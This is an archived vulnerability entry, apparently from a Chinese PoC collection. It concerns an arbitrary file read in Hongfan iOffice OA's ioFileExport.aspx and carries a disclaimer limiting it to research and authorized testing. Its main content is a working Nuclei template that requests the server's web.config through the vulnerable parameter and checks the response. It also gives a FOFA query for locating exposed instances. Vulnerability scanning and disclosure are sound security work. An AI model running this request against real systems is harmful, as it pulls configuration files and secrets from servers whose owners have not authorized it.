---
title: 'hongfan-ioffice-lfi: Hongfan OA ioFileExport.aspx - Arbitrary File Read'
cve: ''
severity: 中危
type: ''
vendor: ''
product: hongfan ioffice
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-lfi.yaml
biupoc_url: https://poc.biu.life/ti/pH9NdACzD0UBvmLmVNysovfc2uqvW3-3kHR9qwb-heloDhBQqer_oakxm5mD1Ux1wASDJSYSzYQH8Nl_g2QkuqvT2MtkW7PdTTSP7q3G_VfEPX8vkySilw
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/7987
- https://www.xsssql.com/article/93.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-lfi.yaml
- https://s4e.io/tools/hongfan-oa-arbitrary-file-read
- https://github.com/sbsbzainl/yakit-poc/blob/main/ioffice-oa-LFI.yaml
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
---

# hongfan-ioffice-lfi: Hongfan OA ioFileExport.aspx - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pH9NdACzD0UBvmLmVNysovfc2uqvW3-3kHR9qwb-heloDhBQqer_oakxm5mD1Ux1wASDJSYSzYQH8Nl_g2QkuqvT2MtkW7PdTTSP7q3G_VfEPX8vkySilw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：hongfan ioffice
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Arbitrary File Read vulnerability in the Hongfan OA ioFileExport.aspx file, through which an attacker can obtain sensitive server information

## PoC

```yaml
id: hongfan-ioffice-lfi

info:
  name: Hongfan OA ioFileExport.aspx - Arbitrary File Read
  author: SleepingBag945
  severity: medium
  description: |
    Arbitrary File Read vulnerability in the Hongfan OA ioFileExport.aspx file, through which an attacker can obtain sensitive server information
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E7%BA%A2%E5%B8%86OA/%E7%BA%A2%E5%B8%86OA%20ioFileExport.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
    - https://github.com/qingchenhh/qc_poc/blob/main/Goby/ioffice_file_read.go
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="红帆-ioffice"
  tags: hongfan,lfi,vuln
variables:
  filename: "{{rand_base(5)}}"

http:
  - method: GET
    path:
      - "{{BaseURL}}/ioffice/prg/set/iocom/ioFileExport.aspx?url=/ioffice/web.config&filename={{filename}}.txt&ContentType=application/octet-stream"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "configSection") && contains(body, "iOfficeUpload")'
          - 'contains(header, "application/octet-stream")'
        condition: and
# digest: 4a0a00473045022100baabdaaa1392477bb65d72d34717a3920d8d5ff11ff843f36c941a9f9b51c4a902204d95efc2f8eeb307f8b7d7357eda8d40a5b2b970b514a2176895f1d12c564e51:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hongfan-ioffice-lfi-hongfan-oa-iofileexport-aspx-arbitrary-file-read.yaml`](../../pocs/2025/2025_hongfan-ioffice-lfi-hongfan-oa-iofileexport-aspx-arbitrary-file-read.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/issues/7987
- https://www.xsssql.com/article/93.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-lfi.yaml
- https://s4e.io/tools/hongfan-oa-arbitrary-file-read
- https://github.com/sbsbzainl/yakit-poc/blob/main/ioffice-oa-LFI.yaml
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
